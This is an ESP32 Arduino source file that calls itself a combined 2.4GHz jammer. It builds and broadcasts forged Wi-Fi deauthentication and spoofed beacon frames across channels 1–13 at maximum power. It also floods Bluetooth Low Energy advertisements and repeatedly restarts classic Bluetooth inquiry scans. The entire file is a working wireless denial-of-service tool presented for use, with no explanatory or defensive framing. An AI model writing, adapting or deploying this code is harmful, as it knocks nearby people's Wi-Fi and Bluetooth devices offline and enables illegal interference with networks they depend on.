#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_coexist.h>
#include "BLEDevice.h"
#include "BLEServer.h"
#include "BLEAdvertising.h"
#include "BluetoothSerial.h"
#include "esp_bt.h"
#include "esp_bt_main.h"
#include "esp_gap_bt_api.h"

BluetoothSerial SerialBT;
BLEServer* pServer = nullptr;
BLEAdvertising* pAdvertising = nullptr;
const uint8_t broadcastMac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

void generateRandomMAC(uint8_t* mac) {
  for (int i = 0; i < 6; i++) mac[i] = esp_random() & 0xFF;
  mac[0] |= 0x02;
  mac[0] &= 0xFE;
}

int buildDeauthFrame(uint8_t* frame, const uint8_t* dest, const uint8_t* src, const uint8_t* bssid) {
  frame[0] = 0xC0; frame[1] = 0x00; frame[2] = 0x00; frame[3] = 0x00;
  memcpy(&frame[4], dest, 6);
  memcpy(&frame[10], src, 6);
  memcpy(&frame[16], bssid, 6);
  frame[22] = 0x00; frame[23] = 0x00;
  frame[24] = 0x07; frame[25] = 0x00;
  return 26;
}

int buildBeaconFrame(uint8_t* frame, const uint8_t* bssid, uint8_t channel) {
  memset(frame, 0, 60);
  frame[0] = 0x80; frame[1] = 0x00; frame[2] = 0x00; frame[3] = 0x00;
  memcpy(&frame[4], broadcastMac, 6);
  memcpy(&frame[10], bssid, 6);
  memcpy(&frame[16], bssid, 6);
  frame[22] = 0x00; frame[23] = 0x00;
  frame[24] = 0x00;
  frame[32] = 0x64; frame[33] = 0x00;
  frame[34] = 0x01; frame[35] = 0x00;
  frame[36] = 0x00; frame[37] = 0x04;
  frame[38] = 'J'; frame[39] = 'A'; frame[40] = 'M'; frame[41] = '!';
  frame[42] = 0x01; frame[43] = 0x01; frame[44] = 0x82;
  frame[45] = 0x03; frame[46] = 0x01; frame[47] = channel;
  return 48;
}

void wifiFloodTask(void* parameter) {
  uint8_t deauthFrame[26];
  uint8_t beaconFrame[60];
  uint8_t srcMac[6];
  uint8_t bssid[6];
  int okCount = 0, errCount = 0;

  while (true) {
    for (uint8_t ch = 1; ch <= 13; ch++) {
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      delay(1);
      generateRandomMAC(srcMac);
      generateRandomMAC(bssid);

      buildBeaconFrame(beaconFrame, bssid, ch);
      for (int i = 0; i < 20; i++) {
        esp_err_t r = esp_wifi_80211_tx(WIFI_IF_AP, beaconFrame, 48, false);
        if (r == ESP_OK) okCount++; else errCount++;
      }

      buildDeauthFrame(deauthFrame, broadcastMac, srcMac, bssid);
      for (int i = 0; i < 20; i++) {
        esp_err_t r = esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, 26, false);
        if (r == ESP_OK) okCount++; else errCount++;
      }
    }
    Serial.printf("WiFi TX ok=%d err=%d heap=%d\n", okCount, errCount, ESP.getFreeHeap());
    okCount = errCount = 0;
  }
}

void bleFloodTask(void* parameter) {
  while (true) {
    uint8_t mac[6];
    generateRandomMAC(mac);
    BLEAdvertisementData advData;
    BLEAdvertisementData scanData;
    advData.setFlags(0x06);
    advData.setName("JAM");
    advData.setManufacturerData(std::string((char*)mac, 6));
    scanData.setName("JAMMER");
    pAdvertising->setAdvertisementData(advData);
    pAdvertising->setScanResponseData(scanData);
    pAdvertising->start();
    delay(2);
    pAdvertising->stop();
  }
}

void btClassicFloodTask(void* parameter) {
  esp_bt_gap_start_discovery(ESP_BT_INQ_MODE_GENERAL_INQUIRY, 10, 0);
  while (true) {
    esp_bt_gap_cancel_discovery();
    delay(1);
    esp_bt_gap_start_discovery(ESP_BT_INQ_MODE_GENERAL_INQUIRY, 10, 0);
    delay(5);
  }
}

void setup() {
  Serial.begin(115200);
  delay(1000);
  Serial.println("Combined 2.4GHz Jammer starting...");

  // Wi-Fi APSTA mode required for WIFI_IF_AP raw TX
  WiFi.mode(WIFI_MODE_APSTA);
  WiFi.softAP("JAM", "12345678", 1, 0, 4);
  esp_wifi_set_max_tx_power(80);
  esp_wifi_set_ps(WIFI_PS_NONE);
  esp_coex_preference_set(ESP_COEX_PREFER_BALANCE);

  // Classic BT
  SerialBT.begin("ESP32_JAM");

  // BLE
  BLEDevice::init("JAMMER");
  pServer = BLEDevice::createServer();
  pAdvertising = BLEDevice::getAdvertising();
  pAdvertising->setMinInterval(0x20);
  pAdvertising->setMaxInterval(0x20);

  BaseType_t t1 = xTaskCreatePinnedToCore(wifiFloodTask, "WiFiFlood", 4096, NULL, 12, NULL, 0);
  BaseType_t t2 = xTaskCreatePinnedToCore(bleFloodTask, "BLEFlood", 4096, NULL, 10, NULL, 1);
  BaseType_t t3 = xTaskCreatePinnedToCore(btClassicFloodTask, "BTClassic", 4096, NULL, 10, NULL, 1);
  Serial.printf("Tasks: %d %d %d\n", t1, t2, t3);
  Serial.println("Jammer active.");
}

void loop() {
  delay(1000);
}
